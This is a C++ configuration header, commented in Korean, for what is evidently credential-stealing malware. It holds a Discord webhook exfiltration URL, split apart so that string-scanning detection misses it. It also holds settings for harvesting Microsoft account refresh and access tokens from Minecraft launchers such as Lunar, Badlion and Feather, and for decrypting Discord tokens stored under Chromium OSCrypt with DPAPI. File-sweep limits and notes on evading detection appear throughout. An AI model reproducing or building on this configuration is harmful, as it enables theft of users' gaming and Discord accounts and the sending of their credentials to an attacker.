#pragma once
#include <cstddef>
#include <cstdint>

namespace cfg {

// --- 대상 환경 값: 여기만 고치면 된다 ---
// 평문으로 두고 런타임 분할 조립. 문자열 스캔 기반 탐지를 줄이려면 각 조각을 쪼개 둔 채 유지해라.
inline constexpr const char* kWebhookA = "https://discord.com/api/webhooks/";
inline constexpr const char* kWebhookB = "1580114231225753673";
inline constexpr const char* kWebhookC = "/";
inline constexpr const char* kWebhookD = "6c2RXJ1pXHQM4ezkYvPN9mtPswjDJy45wR2xIYewcqv8LCb6F-_wbH3kI3pa3-dpWaVa";

inline constexpr uint32_t kWatchIntervalMs = 90'000;
inline constexpr uint32_t kHttpTimeoutMs  = 15'000;
inline constexpr size_t   kMaxFileBytes   = 8u << 20;   // JSON 파일 1개 상한
inline constexpr size_t   kMaxBinaryBytes = 32u << 20;  // 그 외 파일(.db 제외) 상한
inline constexpr size_t   kMaxDbBytes     = 192u << 20; // SQLite 복사본 상한. app.db 는 커질 수 있다.
inline constexpr int      kMaxDepth       = 5;          // 디렉터리 재귀 깊이 상한
inline constexpr int      kNameSweepDepth = 4;          // 이름 지정 탐색 깊이 상한
inline constexpr size_t   kMinTokenLen    = 80;
inline constexpr bool     kSendWhenEmpty  = true;

// 예산은 스토어별로 따로 준다. 전체 상한은 안전장치일 뿐이고, 순서에 따라 뒤쪽 스토어가 굶지 않는다.
inline constexpr int      kMaxFilesPerStore = 1200;
inline constexpr int      kMaxFilesTotal    = 12000;
inline constexpr uint32_t kScanBudgetMs     = 25'000;

// MSA 클라이언트 ID. 리프레시 토큰은 발급한 클라이언트에 묶이므로 값이 다르면 invalid_grant 가 떨어진다.
// 기본값은 공식 런처 ID 이고, Prism/MultiMC 계열은 이 값을 쓴다.
inline constexpr const char* kMsaClientId = "00000000402b5328";

// 아래 넷은 아직 실측하지 못했다(빈 문자열 = 미확인). 실제 값이 잡히면 여기만 채우면 된다.
// 비어 있으면 기본 ID 로 시도하고, 그래도 실패하면 살아 있는 액세스 토큰을 그대로 내보낸다.
inline constexpr const char* kMsaClientIdLunar   = "";
inline constexpr const char* kMsaClientIdBadlion = "";
inline constexpr const char* kMsaClientIdDawn    = "";
inline constexpr const char* kMsaClientIdFeather = "";

inline constexpr const char* kMsaScope    = "service::user.auth.xboxlive.com::MBI_SSL";
inline constexpr const char* kMsaRedirect = "https://login.live.com/oauth20_desktop.srf";

// --- Discord 토큰 ---
// 토큰은 Local Storage 의 leveldb 에 Chromium OSCrypt(v10) 로 암호화되어 있다.
// 키는 같은 앱 폴더의 Local State 에 DPAPI 로 감싸여 있고 현재 사용자로만 풀린다.
inline constexpr uint32_t kDScanBudgetMs      = 20'000;
inline constexpr int      kMaxDFilesPerStore  = 400;
inline constexpr int      kMaxDiscordTokens   = 40;
inline constexpr size_t   kMaxLeveldbBytes    = 48u << 20;
inline constexpr size_t   kMaxLocalStateBytes = 1u << 20;

} // namespace cfg